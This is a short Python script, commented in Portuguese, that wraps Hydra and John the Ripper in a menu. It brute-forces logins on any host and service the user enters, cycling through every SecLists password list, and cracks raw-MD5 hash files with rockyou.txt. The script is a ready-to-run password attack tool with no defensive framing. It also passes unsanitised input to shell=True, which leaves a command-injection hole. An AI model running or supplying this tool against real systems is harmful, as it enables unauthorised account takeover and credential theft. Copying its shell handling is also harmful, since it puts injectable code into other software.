import os
import subprocess
import json

# Carregar configuração
with open("config.json", "r") as f:
    config = json.load(f)

SEC_LISTS_PATH = config["seclists_path"]
OUTPUT_DIR = config["output_directory"]

PASSWORD_LISTS = [os.path.join(SEC_LISTS_PATH, "Passwords", f) for f in os.listdir(os.path.join(SEC_LISTS_PATH, "Passwords"))]

def hydra_attack(target, service):
    output = os.path.join(OUTPUT_DIR, f"{target}_hydra.txt")
    for wordlist in PASSWORD_LISTS:
        command = f"hydra -L users.txt -P {wordlist} {target} {service} -o {output}"
        subprocess.run(command, shell=True)
    print(f"\n✅ Ataque de força bruta concluído. Resultados salvos em: {output}")

def john_attack(hash_file):
    output = os.path.join(OUTPUT_DIR, "john_results.txt")
    command = f"john --wordlist={SEC_LISTS_PATH}/Passwords/rockyou.txt {hash_file} --format=raw-md5 --pot={output}"
    subprocess.run(command, shell=True)
    print(f"\n✅ John the Ripper finalizado. Resultados salvos em: {output}")

def run():
    print("\n1. Ataque com Hydra")
    print("2. Quebra de Hashes com John the Ripper")

    choice = input("\nDigite o número da opção: ")

    if choice == "1":
        target = input("\n📌 Digite o IP/Host alvo: ")
        service = input("\n🔍 Digite o serviço alvo (ex: ssh, ftp, http-form-post): ")
        hydra_attack(target, service)
    elif choice == "2":
        hash_file = input("\n📌 Digite o caminho do arquivo com hashes: ")
        john_attack(hash_file)
    else:
        print("\n❌ Opção inválida!")
        run()
